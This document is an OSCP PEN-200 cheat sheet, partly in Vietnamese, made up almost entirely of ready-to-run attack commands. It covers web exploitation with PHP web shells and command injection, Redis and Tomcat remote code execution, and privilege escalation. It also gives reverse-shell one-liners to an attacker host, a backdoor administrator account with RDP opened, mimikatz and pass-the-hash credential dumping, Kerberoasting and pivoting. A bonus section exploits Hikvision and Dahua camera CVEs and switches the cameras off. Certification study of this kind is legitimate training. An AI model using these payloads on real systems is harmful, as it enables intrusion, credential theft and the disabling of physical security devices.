# OSCP PEN-200 — Cheat Sheet

> **Notion Resources:**
> - [OSCP 2026 Resource](https://app.notion.com/p/OSCP-2026-Resource-38ffc7553bcc801f8c3cd93231135ebc)
> - [Flow 2026 OSCP](https://app.notion.com/p/Flow-2026-OSCP-3aefc7553bcc80b2b828d6b5d6edfd1b)
> - [PEN-200 IP/MAC 2026 — Ligolo module port forwarding](https://app.notion.com/p/PEN-200-IPMAC-2026-351fc7553bcc802dbf7fd6f62274ee99)

---

j-info ctfsite github

## HOST DISCOVERY

```bash
for i in $(seq 1 254); do (ping -c1 -W1 192.168.100.$i &>/dev/null && echo "UP: 192.168.100.$i") & done; wait
SUBNET=172.16.1
for i in $(seq 1 254); do (ping -c1 -W1 ${SUBNET}.$i &>/dev/null && echo "UP: ${SUBNET}.$i") & done; wait
1..254 | ForEach-Object { $ip="192.168.1.$_"; if(Test-Connection -Count 1 -Quiet $ip -ErrorAction SilentlyContinue){ Write-Host "UP: $ip" } }
nmap -sn 192.168.100.0/24 --open
fping -a -g 192.168.100.0/24 2>/dev/null
proxychains nmap -sT -Pn --open -p 22,80,443,445,3389,8080 192.168.1.0/24
```

**Nmap chien luoc:**
```bash
nmap -p- --min-rate 5000 -Pn IP -oN ports.txt
ports=$(grep "^[0-9]" ports.txt | cut -d'/' -f1 | tr '\n' ',')
nmap -sV -sC -p $ports IP -oN detail.txt
nmap -sU --top-ports 20 IP
```

**Port Knocking:**
```bash
cat /etc/knockd.conf   # sequence = 7000,8000,9000  seq_timeout = 5

# Tool knock:
knock 192.168.111.3 7000 8000 9000

# Nmap (khong can cai them):
nmap -Pn --max-retries 0 -p 7000 192.168.111.3
nmap -Pn --max-retries 0 -p 8000 192.168.111.3
nmap -Pn --max-retries 0 -p 9000 192.168.111.3

# bash + nc (backup):
for p in 7000 8000 9000; do nc -z -w1 192.168.111.3 $p; done

nmap -Pn -p 22 192.168.111.3   # verify port da mo
# Tim sequence: /etc/knockd.conf   git history: git log -p --all | grep -i knock
```

---

## WEB ATTACKS

### Enumeration
```bash
gobuster dir -u http://IP -w /usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt \
  -x php,html,txt,bak,zip,old -t 40
ffuf -u http://IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -ac -e .php,.bak,.zip,.old,.conf -t 40
nikto -h http://IP -C all
whatweb http://IP
```

### Git / Backup File Exposure
```bash
# Buoc 1: Confirm .git
curl -s http://IP/.git/HEAD
# → "ref: refs/heads/main"  DAY! Dump duoc

# Buoc 2: Dump
git-dumper http://IP/.git/ /tmp/git_dump/

# Buoc 3: Xem commit history
cd /tmp/git_dump/
git log --oneline
git log --all --oneline
git log --oneline --graph --all

# Buoc 4: Xem commit dang nghi
git show COMMIT_HASH
# → -DB_PASSWORD=SuperSecret2024!   dong bi xoa = CREDS!
git diff HEAD~1 HEAD

# Buoc 5: Auto-search secrets trong toan bo history
git log -p --all | grep "^-" | grep -i "pass\|key\|secret\|token\|api"

# Buoc 6: Tim file bi xoa
git log --all --diff-filter=D --summary | grep "delete"
git show COMMIT_HASH:path/to/deleted/file

# Buoc 7: Checkout commit cu
git stash && git checkout COMMIT_HASH
ls -la && cat config/database.php
git checkout main

# Buoc 8: Grep source code hien tai
grep -ri "password\|secret\|key" /tmp/git_dump/ | grep -v ".git"

# Backup files hay bi quen:
curl -s http://IP/.env
curl -s http://IP/wp-config.php.bak
curl -s http://IP/.htpasswd
curl -s http://IP/phpinfo.php
gobuster dir -u http://IP -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,php.bak,bak,old,zip,tar.gz,conf,sql,log -t 40
```

### VHOST / Subdomain Enumeration
```bash
curl -s http://IP/ | wc -c     # lay default response size
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://IP -H "Host: FUZZ.target.htb" -fs SIZE -t 40
gobuster vhost -u http://target.htb -w subdomains-top1million-5000.txt --append-domain
echo "IP subdomain.target.htb" >> /etc/hosts
```

### SQL Injection
```bash
sqlmap -u "http://IP/page?id=1" --dbs
sqlmap -u "http://IP/page?id=1" -D dbname --tables
sqlmap -u "http://IP/page?id=1" -D dbname -T users --dump
sqlmap -u "http://IP/login" --data="user=admin&pass=test" --dbs
sqlmap -r request.txt --level=5 --risk=3 --dbs
```

### LFI / RCE
```bash
curl "http://IP/page?file=../../../../etc/passwd"
curl "http://IP/?page=php://filter/convert.base64-encode/resource=index.php"
curl "http://IP/?page=data://text/plain,<?php system('id');?>"
# Log poisoning:
curl "http://IP/" -H "User-Agent: <?php system(\$_GET['cmd']); ?>"
curl "http://IP/?file=/var/log/apache2/access.log&cmd=id"
```

### File Upload Bypass
```bash
mv shell.php shell.phtml      # alternative extension
# Burp: doi Content-Type: image/jpeg
printf "GIF89a" > shell.php.gif && cat evil.php >> shell.php.gif
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

### Command Injection
```bash
# Test: ; id    | id    && id    $(id)
# Bypass spaces: ${IFS}
curl "http://IP/ping?ip=;bash+-c+'bash+-i+>%26+/dev/tcp/KALI/4444+0>%261'"
```

---

## NETWORK SERVICES

### SMB (445)
```bash
netexec smb IP -u '' -p '' --shares
smbclient -L //IP/ -N
smbclient //IP/ShareName -N
smbmap -H IP -u '' -p ''
netexec smb IP -u USER -p PASS --shares
netexec smb IP -u USER -p PASS --sam
netexec smb IP -u USER -p PASS -x "whoami"
smbclient //IP/Share -N -c 'recurse ON; mget *'
```

### MSSQL (1433)
```bash
impacket-mssqlclient USER:PASS@IP
# SQL> enable_xp_cmdshell
# SQL> xp_cmdshell "whoami"
netexec mssql IP -u USER -p PASS -q "SELECT @@version"
```

### MySQL (3306)
```bash
mysql -u root -p'' -h IP
# SHOW DATABASES; USE db; SHOW TABLES; SELECT * FROM users;
# SELECT LOAD_FILE('/etc/passwd');
# SELECT '<?php system($_GET["cmd"]);?>' INTO OUTFILE '/var/www/html/shell.php';
```

### Redis (6379)
```bash
redis-cli -h IP ping && redis-cli -h IP keys '*'
# RCE via SSH keys:
redis-cli -h IP config set dir /root/.ssh/
redis-cli -h IP config set dbfilename authorized_keys
redis-cli -h IP set crack "\n\n$(cat /tmp/key.pub)\n\n" && redis-cli -h IP save
ssh -i /tmp/key root@IP
```

### FTP (21)
```bash
ftp IP   # thu anonymous / anonymous
# binary  → get file  → put shell.php  → mget *
```

### Tomcat (8080)
```bash
# Default: admin:admin  tomcat:tomcat  manager:manager
msfvenom -p java/jsp_shell_reverse_tcp LHOST=KALI LPORT=4444 -f war -o shell.war
curl http://IP:8080/manager/text/deploy?path=/shell -u admin:admin -T shell.war
curl http://IP:8080/shell/
```

---

## LINUX PRIVILEGE ESCALATION

```bash
id; sudo -l; uname -a
find / -perm -4000 2>/dev/null           # SUID
find / -perm -2000 2>/dev/null           # SGID
crontab -l; cat /etc/crontab; ls /etc/cron.*
env; cat ~/.bash_history
wget http://KALI/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh | tee /tmp/lpe.txt

# Sudo abuse:
sudo vim -c ':!bash'
sudo find / -exec bash -i \;
sudo python3 -c 'import os; os.system("/bin/bash")'

# Writable /etc/passwd:
openssl passwd -1 -salt salt password123
echo 'hacker:HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker

# Cron writable script:
echo 'bash -i >& /dev/tcp/KALI/4444 0>&1' > /path/to/cron/script.sh

# Capability:
getcap -r / 2>/dev/null
```

---

## WINDOWS PRIVILEGE ESCALATION

```powershell
whoami /all
systeminfo
wmic qfe list brief
cmdkey /list    # saved credentials
Get-ChildItem "C:\Users" -Recurse -Include *.txt,*.xml,*.ini 2>$null | Select-String "password"
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run

# SeImpersonatePrivilege (PrintSpoofer / GodPotato):
whoami /priv | findstr "Impersonate"
.\GodPotato.exe -cmd "nc.exe KALI 4444 -e cmd"
.\PrintSpoofer.exe -i -c cmd

# AlwaysInstallElevated:
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f msi -o shell.msi
msiexec /quiet /qn /i C:\temp\shell.msi

# DLL Hijacking:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f dll -o missing.dll
```

---

## WINDOWS BACKDOOR

```powershell
net user hacker Password123! /add
net localgroup administrators hacker /add
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall add rule name="RDP" protocol=TCP dir=in localport=3389 action=allow
evil-winrm -i IP -u USER -p PASS
```

---

## DUMP CREDENTIALS

```bash
# Kali:
impacket-secretsdump USER:PASS@IP
impacket-secretsdump -hashes :NTLM_HASH USER@IP   # pass-the-hash

# Windows:
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"

# SAM dump:
reg save HKLM\SAM C:\temp\sam.hive
reg save HKLM\SYSTEM C:\temp\system.hive
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# Spray:
netexec smb SUBNET/24 -u USER -p PASS --continue-on-success
evil-winrm -i IP -u Administrator -H NTLM_HASH
impacket-psexec -hashes :NTLM_HASH Administrator@IP
```

---

## ACTIVE DIRECTORY

```bash
# BloodHound:
bloodhound-python -u USER -p PASS -d DOMAIN.LOCAL -ns IP -c all

# Kerberoast:
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip IP -request -outputfile kerb.txt
hashcat -m 13100 kerb.txt rockyou.txt

# AS-REP Roast:
impacket-GetNPUsers DOMAIN/ -dc-ip IP -usersfile users.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt

# Pass-the-Ticket:
impacket-getTGT DOMAIN/USER:PASS -dc-ip IP
export KRB5CCNAME=USER.ccache
impacket-psexec -k -no-pass DOMAIN/USER@TARGET

# ACL Abuse (GenericAll):
net rpc password TARGET_USER NewPass123! -U DOMAIN/ATTACKER%AttackerPass -S DC_IP
```

---

## THREE-ZONE PIVOTING

**proxychains4.conf:**
```ini
dynamic_chain
quiet_mode
#proxy_dns

[ProxyList]
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
```

**SSH Tunneling:**
```bash
# Local Port Forward: forward port ve Kali
# ssh -L LOCAL_PORT:INTERNAL_IP:INTERNAL_PORT USER@JUMP_IP
ssh -L 8080:192.168.1.100:80 user@10.10.10.5

# Dynamic SOCKS5:
ssh -D 1080 user@10.10.10.5
proxychains nmap -sT -Pn 192.168.1.0/24

# Reverse (tu target tunnel ve Kali):
ssh -R 4444:127.0.0.1:4444 kali@KALI_IP
```

**Chisel:**
```bash
# Layer 1: Kali → Vung 2
# [KALI]
./chisel server -p 8989 --reverse --socks5
# [PIVOT1]
./chisel client KALI_IP:8989 R:1080:socks

# Layer 2: Kali → Vung 2 → Vung 3
# [PIVOT1]
./chisel server -p 9999 --reverse --socks5
# [PIVOT2 — qua proxychains]
proxychains ./chisel client PIVOT1_IP:9999 R:1081:socks

# Windows:
.\chisel.exe client KALI_IP:8989 R:1080:socks
```

**Ligolo-ng:**
```bash
# [KALI] Setup:
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601

# [TARGET]
./agent -connect KALI_IP:11601 -ignore-cert

# [KALI Console]
session → ifconfig → start
sudo ip route add 192.168.100.0/24 dev ligolo
# Dung tool truc tiep khong can proxychains!
```

**netsh portproxy (Windows):**
```powershell
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 \
  connectaddress=192.168.1.100 connectport=4444
netsh interface portproxy show all
```

---

## PASSWORD CRACKING

**Nhan dang hash:**

| Dau hieu | Loai | hashcat -m | john --format |
|----------|------|-----------|---------------|
| 32 hex, khong prefix | NTLM | 1000 | nt |
| user::DOMAIN:chall:hash:blob | NTLMv2 | 5600 | netntlmv2 |
| $6$salt$hash | sha512crypt | 1800 | sha512crypt |
| $krb5tgs$23$*user*... | Kerberoast | 13100 | krb5tgs |
| $krb5asrep$23$user@... | AS-REP Roast | 18200 | krb5asrep |
| $keepass$2*rounds*... | KeePass | 13400 | keepass |
| $2y$cost$... | bcrypt | 3200 | bcrypt |
| $1$... | md5crypt | 500 | md5crypt |

```bash
hash-identifier 'HASH'
hashid 'HASH'
hashcat 'HASH'   # tu goi y mode
```

**Giai phau hash:**

- **NTLM**: `8846f7...` 32 hex, khong salt, MD4(UTF-16LE(pass)) → crack cuc nhanh!
- **NTLMv2**: `user::DOMAIN:challenge:HMAC-MD5:blob` — copy NGUYEN DONG tu Responder
- **sha512crypt**: `$6$rounds=5000$salt$86chars` — rat cham, tranh crack
- **bcrypt**: `$2y$12$22charSalt..31charHash` — $2y$=PHP, 12=cost=2^12 vong — cuc cham
- **Kerberoast**: `$krb5tgs$23$*user$REALM$SPN*$enc` — 23=RC4, co SPN → m=13100
- **AS-REP**: `$krb5asrep$23$user@REALM:enc` — khong co SPN → m=18200
- **KeePass**: keepass2john them `dbname:` prefix → phai sed bo truoc hashcat

```bash
# Hashcat:
hashcat -m 1000  ntlm.txt rockyou.txt
hashcat -m 5600  ntlmv2.txt rockyou.txt
hashcat -m 13100 kerb.txt rockyou.txt
hashcat -m 18200 asrep.txt rockyou.txt
hashcat -m 1000  ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# John:
john --wordlist=rockyou.txt hash.txt
john --format=nt --wordlist=rockyou.txt ntlm.txt
john --show hash.txt

# File extraction:
ssh2john id_rsa > id_rsa.hash && john id_rsa.hash
zip2john file.zip > zip.hash && john zip.hash
keepass2john db.kdbx > kp.hash
sed 's/^[^:]*://' kp.hash > kp_clean.hash && hashcat -m 13400 kp_clean.hash rockyou.txt
ansible2john vault_file > vault.hash && john vault.hash

# Loi hay gap:
# "No hashes loaded" → sai format file
# "Separator unmatched" → NTLMv2 bi cat → copy nguyen dong tu Responder
# KeePass "token length exception" → con prefix dbname: → sed bo truoc
```

---

## REVERSE SHELL

```bash
nc -lvnp 4444
rlwrap nc -lvnp 4444

bash -i >& /dev/tcp/KALI/4444 0>&1
bash -c 'bash -i >& /dev/tcp/KALI/4444 0>&1'

python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("KALI",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

powershell -NoP -NonI -W Hidden -Exec Bypass -c "$c=New-Object System.Net.Sockets.TCPClient('KALI',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$e=([text.encoding]::ASCII).GetBytes($r2);$s.Write($e,0,$e.Length)}"

msfvenom -p linux/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f elf -o shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI LPORT=4444 -f exe -o shell.exe

# Upgrade shell:
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z → stty raw -echo; fg → export TERM=xterm
```

---

## OT/ICS — TẮT CAMERA (BONUS LAB)

> **Flow:** Ghep flag tu cac may → password giai nen → nhan file huong dan + IP subnet moi → scan camera → khai thac → tat 3 camera.

```bash
# Buoc 1: Giai nen
unzip -P "PASSWORD_GHEP" bonus.zip
7z x bonus.7z -pPASSWORD_GHEP

# Buoc 2: Scan camera ports
nmap -sV -p 80,443,554,8080,8554,8000,37777,34567 SUBNET/24 --open
# 554=RTSP  8000=Hikvision  37777=Dahua
nmap --script rtsp-url-brute -p 554 IP

# Buoc 3: Default creds
# Hikvision: admin:12345  admin:admin  admin:Admin12345
# Dahua:     admin:admin  admin:(blank)  888888:888888
# Axis:      root:pass   root:root

# Buoc 4: CVE
# Hikvision RCE CVE-2021-36260:
curl -s "http://IP/SDK/webLanguage" --data '<?xml version="1.0"?><language>$(id)</language>'
# Hikvision Auth Bypass CVE-2017-7921:
curl "http://IP/system/deviceInfo?auth=YWRtaW46MTIZNDU="
searchsploit hikvision && searchsploit dahua camera

# Buoc 5: Tat camera
# Hikvision API:
curl -u admin:12345 "http://IP/ISAPI/System/reboot" -X PUT
curl -u admin:12345 "http://IP/ISAPI/Streaming/channels/101" \
  -X PUT -d '<StreamingChannel><enabled>false</enabled></StreamingChannel>'

# Dahua API:
curl -u admin: "http://IP/cgi-bin/configManager.cgi?action=setConfig&Encode[0].Enable=false"

# RTSP verify:
ffprobe rtsp://IP:554/stream      # → "Connection refused" = tat thanh cong
ffplay rtsp://admin:pass@IP:554/h264/ch1/main/av_stream

# Shell tren camera (Linux):
ps aux | grep -i stream && kill -9 PID
```

---

## TOOLS / FILE TRANSFER

```bash
# Linux:
wget http://KALI/file -O /tmp/file
curl http://KALI/file -o /tmp/file
python3 -m http.server 80

# Windows:
certutil -urlcache -split -f http://KALI/file.exe C:\temp\file.exe
iwr http://KALI/file.exe -OutFile C:\temp\file.exe
# SMB:
impacket-smbserver share . -smb2support
# Target: copy \\KALI\share\file.exe C:\temp\
```

---

## CHECKLIST MOI MAY

```
[ ] nmap -p- → save → nmap -sV -sC tren ports tim duoc
[ ] Voi moi service: enum → version → searchsploit
[ ] Web: gobuster + ffuf + .git exposure + backup files
[ ] SMB: null session → list shares → doc tat ca
[ ] FTP: thu anonymous
[ ] SSH: thu creds tim duoc
[ ] Vao duoc: id → sudo -l → SUID → cron → linpeas
[ ] PrivEsc xong: dump /etc/shadow → dump creds → reuse
[ ] ifconfig → ip route → phat hien subnet moi?
[ ] Subnet moi → dat pivot NGAY (Chisel hoac Ligolo-ng)
[ ] Pivot xong → scan subnet moi → lap lai tu dau
```
